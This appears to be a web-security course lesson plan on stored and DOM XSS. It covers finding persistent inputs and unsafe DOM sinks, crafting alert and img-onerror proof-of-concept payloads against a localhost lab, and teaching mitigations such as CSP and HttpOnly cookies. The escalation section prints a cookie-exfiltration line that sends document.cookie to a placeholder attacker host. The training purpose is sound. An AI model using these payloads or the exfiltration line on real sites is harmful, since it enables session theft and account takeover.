
# Session B — Stored & DOM XSS + escalation — Expanded Step-by-step

## Stored XSS — Theory & Demo
Stored XSS occurs when the server stores attacker-supplied content and serves it later to users unsafely.

### Instructor demo — stored XSS
1. **Find persistent input fields.** Look for comment boxes, product reviews, profile fields.
2. **Inject benign payload.** Paste `<script>alert('xss-stored')</script>` or the instructor-approved benign modal into the input and submit.
3. **Demonstrate persistence.** Open the page in a different browser session or after logging out to show payload executes for others.

## DOM XSS — Theory & Demo
DOM XSS happens entirely in the browser when scripts insert untrusted data into the DOM using unsafe sinks.

### Instructor demo — DOM XSS
1. **Search for sinks.** In DevTools Sources or by searching the shipped JS, look for `innerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, `new Function`.
2. **Identify sources.** Common sources include `location.hash`, `location.search`, `document.referrer`, `document.cookie`.
3. **Craft fragment PoC.** If `element.innerHTML = location.hash` exists, craft URL `http://localhost:3000/page#<img src=x onerror=alert('xss-dom')>` and load it. Demonstrate alert.
4. **Explain differences vs reflected/stored.** DOM XSS is client-only and often requires crafting special fragment or query strings.

## Escalation discussion (conceptual)
- Show how an attacker could exfiltrate cookies with `fetch('https://attacker/?c='+encodeURIComponent(document.cookie))` (do NOT run in lab). Emphasize ethics and legality; show code as example only.

## Mitigation topics (demo & practice)
- **Contextual encoding:** show template engine escaping for HTML, attributes, JS, and URLs.
- **CSP basics:** simulate `Content-Security-Policy: script-src 'self'` and explain nonce/hash approaches for safe inline scripts.
- **HTTPOnly:** demonstrate concept that JS cannot read HTTPOnly cookies (show attempt in console failing).

## Student exercises — step-by-step
1. **Stored XSS:** Find persistent field; inject approved payload (alert/modal); verify persistence in another session; screenshot evidence.
2. **DOM XSS:** Search JS for sinks; craft fragment/hash URL to trigger alert; submit PoC URL and description of the sink.
3. **Mitigation test:** Use reverse proxy to inject CSP/script-src 'self' and show payload is blocked; capture Network tab showing CSP header present.

## Assessment checklist
- Stored XSS PoC (screenshot) — Y/N
- DOM XSS PoC (URL + explanation) — Y/N
- Mitigation proposed and validated (proxy/CSP evidence) — Y/N
